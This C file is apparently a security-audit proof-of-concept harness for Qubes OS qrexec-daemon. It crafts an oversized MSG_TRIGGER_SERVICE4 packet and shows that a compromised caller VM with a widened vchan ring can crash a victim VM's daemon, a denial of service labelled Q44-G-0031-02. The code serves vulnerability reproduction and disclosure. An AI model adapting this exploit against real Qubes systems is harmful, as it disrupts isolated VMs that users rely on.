#include <assert.h>
#include <errno.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/un.h>
#include <sys/wait.h>
#include <unistd.h>

#define main qrexec_daemon_real_main
#include "<lanes>/qubeswave/trees/r44/qubes-core-qrexec/daemon/qrexec-daemon.c"
#undef main

libvchan_t *libvchan_server_init(int d, int p, size_t r, size_t w) { (void)d;(void)p;(void)r;(void)w; return NULL; }
libvchan_t *libvchan_client_init(int d, int p) { (void)d;(void)p; return NULL; }
libvchan_t *libvchan_client_init_async(int d, int p, int *wf) { (void)d;(void)p;(void)wf; return NULL; }
int libvchan_client_init_async_finish(libvchan_t *c, bool b) { (void)c;(void)b; return -1; }
int libvchan_is_open(libvchan_t *c) { return c ? c->is_open : 0; }
void libvchan_close(libvchan_t *c) { if (c) c->is_open = 0; }
int libvchan_write(libvchan_t *c, const void *d, size_t s) { (void)c;(void)d; return (int)s; }
int libvchan_read(libvchan_t *c, void *d, size_t s) { return libvchan_recv(c, d, s); }
int libvchan_buffer_space(libvchan_t *c) { return c ? (int)c->write_ring_size : 0; }
int libvchan_data_ready(libvchan_t *c) { return c ? (int)(c->rx_len - c->rx_pos) : 0; }
int libvchan_fd_for_select(libvchan_t *c) { (void)c; return -1; }
int libvchan_wait(libvchan_t *c) { (void)c; return 0; }

int libvchan_send(libvchan_t *c, const void *d, size_t s) {
    (void)d;
    c->send_calls++;
    if (s > c->write_ring_size) {
        c->failed_send_size = s;
        errno = EMSGSIZE;
        return -1;
    }
    return (int)s;
}

int libvchan_recv(libvchan_t *c, void *d, size_t s) {
    if (s > c->read_ring_size) {
        c->failed_recv_size = s;
        errno = EMSGSIZE;
        return -1;
    }
    size_t avail = c->rx_len - c->rx_pos;
    if (s > avail) return -1;
    memcpy(d, c->rx_buf + c->rx_pos, s);
    c->rx_pos += s;
    return (int)s;
}

static unsigned char *build_trigger_service4_pkt(const char *target, const char *svc_name, size_t *out_len) {
    size_t svc_len = strlen(svc_name) + 1;
    size_t body_len = sizeof(struct trigger_service_params4) + svc_len;
    unsigned char *pkt = calloc(1, sizeof(struct msg_header) + body_len);
    assert(pkt != NULL);
    struct msg_header hdr = { .type = MSG_TRIGGER_SERVICE4, .len = (uint32_t)body_len };
    memcpy(pkt, &hdr, sizeof(hdr));
    struct trigger_service_params4 *p4 = (struct trigger_service_params4 *)(pkt + sizeof(hdr));
    strncpy(p4->source_domain, "caller", sizeof(p4->source_domain) - 1);
    strncpy(p4->target_domain, target, sizeof(p4->target_domain) - 1);
    strncpy(p4->request_id.ident, "SOCKET1", sizeof(p4->request_id.ident) - 1);
    memcpy(p4->service_name, svc_name, svc_len);
    *out_len = sizeof(hdr) + body_len;
    return pkt;
}

int main(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    char sdir[] = "/tmp/harness11_XXXXXX";
    assert(mkdtemp(sdir) != NULL);
    socket_dir = sdir;
    default_user = "user";

    char long_svc[4600];
    strcpy(long_svc, "test.Svc+");
    memset(long_svc + 9, 'a', 4491);
    long_svc[4500] = '\0';

    size_t pkt_len = 0;
    unsigned char *pkt = build_trigger_service4_pkt("victim", long_svc, &pkt_len);
    printf("Constructed MSG_TRIGGER_SERVICE4: service_name_len=%zu total_pkt=%zu (<= MAX_SERVICE_NAME_LEN=%d)\n",
           strlen(long_svc), pkt_len, MAX_SERVICE_NAME_LEN);

    printf("\n=== CASE 1 (Control / #11377 baseline): Stock caller with 4096-byte control ring ===\n");
    pid_t pid_ctrl = fork();
    assert(pid_ctrl >= 0);
    if (pid_ctrl == 0) {
        libvchan_t vc = { .rx_buf = pkt, .rx_len = pkt_len, .read_ring_size = 4096, .write_ring_size = 4096, .is_open = 1 };
        vchan = &vc;
        protocol_version = QREXEC_PROTOCOL_V4;
        remote_domain_id = 10;
        remote_domain_name = "caller";
        handle_message_from_agent();
        _exit(0);
    }
    int st_ctrl = 0;
    waitpid(pid_ctrl, &st_ctrl, 0);
    printf("Stock caller qrexec-daemon exit: WIFEXITED=%d WEXITSTATUS=%d (expected 1: self-DoS on recv >4096)\n",
           WIFEXITED(st_ctrl), WEXITSTATUS(st_ctrl));
    assert(WIFEXITED(st_ctrl) && WEXITSTATUS(st_ctrl) == 1);

    printf("\n=== CASE 2 (Q44-G-0031-02 attack): Compromised caller widens ring to 65536 -> kills victim's stock 4096-byte qrexec-daemon ===\n");
    char sock_path[256];
    snprintf(sock_path, sizeof(sock_path), "%s/qrexec.victim", sdir);
    int srv_fd = socket(AF_UNIX, SOCK_STREAM, 0);
    assert(srv_fd >= 0);
    struct sockaddr_un sun = {0};
    sun.sun_family = AF_UNIX;
    strncpy(sun.sun_path, sock_path, sizeof(sun.sun_path) - 1);
    assert(bind(srv_fd, (struct sockaddr *)&sun, sizeof(sun)) == 0);
    assert(listen(srv_fd, 4) == 0);

    pid_t pid_victim = fork();
    assert(pid_victim >= 0);
    if (pid_victim == 0) {
        int cfd = accept(srv_fd, NULL, NULL);
        assert(cfd >= 0);
        close(srv_fd);
        libvchan_t vc_victim = { .read_ring_size = 4096, .write_ring_size = 4096, .is_open = 1 };
        vchan = &vc_victim;
        protocol_version = QREXEC_PROTOCOL_V4;
        remote_domain_id = 20;
        remote_domain_name = "victim";
        for (int i = 0; i < MAX_CLIENTS; i++) used_vchan_ports[i] = -1;
        clients[cfd].state = CLIENT_HELLO;
        send_client_hello(cfd);
        handle_client_hello(cfd);
        handle_cmdline_message_from_client(cfd);
        _exit(0);
    }
    close(srv_fd);

    pid_t pid_caller = fork();
    assert(pid_caller >= 0);
    if (pid_caller == 0) {
        libvchan_t vc_caller = { .rx_buf = pkt, .rx_len = pkt_len, .read_ring_size = 65536, .write_ring_size = 65536, .is_open = 1 };
        vchan = &vc_caller;
        protocol_version = QREXEC_PROTOCOL_V4;
        remote_domain_id = 10;
        remote_domain_name = "caller";

        struct msg_header hdr;
        assert(libvchan_recv(vchan, &hdr, sizeof(hdr)) == (int)sizeof(hdr));
        sanitize_message_from_agent(&hdr);
        struct trigger_service_params4 *p4 = malloc(hdr.len);
        assert(libvchan_recv(vchan, p4, hdr.len) == (int)hdr.len);
        assert(validate_service_name(p4->service_name));
        printf("Caller qrexec-daemon (ring=65536) ACCEPTED MSG_TRIGGER_SERVICE4 len=%u and validated service_name_len=%zu\n",
               hdr.len, strlen(p4->service_name));

        char *cmd = NULL;
        int slen = asprintf(&cmd, "%s:QUBESRPC %s %s", "user", p4->service_name, "caller");
        assert(slen > 4096);
        printf("Caller handle_execute_service_child forwarding cmd len=%d to victim via qrexec_execute_vm()\n", slen);
        bool ok = qrexec_execute_vm("victim", false, 10, cmd, (size_t)slen + 1, p4->request_id.ident, false, false, false);
        printf("Caller qrexec_execute_vm() returned %d; caller qrexec-daemon STILL ALIVE\n", ok ? 1 : 0);
        free(cmd);
        free(p4);
        _exit(0);
    }

    int st_caller = 0, st_victim = 0;
    waitpid(pid_caller, &st_caller, 0);
    waitpid(pid_victim, &st_victim, 0);
    printf("Caller qrexec-daemon exit: WIFEXITED=%d WEXITSTATUS=%d (ALIVE/CLEAN)\n",
           WIFEXITED(st_caller), WEXITSTATUS(st_caller));
    printf("Victim qrexec-daemon exit: WIFEXITED=%d WEXITSTATUS=%d (KILLED via handle_vchan_error(\"send buf\") -> exit(1)!)\n",
           WIFEXITED(st_victim), WEXITSTATUS(st_victim));

    unlink(sock_path);
    rmdir(sdir);
    free(pkt);

    assert(WIFEXITED(st_caller) && WEXITSTATUS(st_caller) == 0);
    assert(WIFEXITED(st_victim) && WEXITSTATUS(st_victim) == 1);
    printf("VERDICT_0031_02: REPRODUCED\n");
    return 0;
}
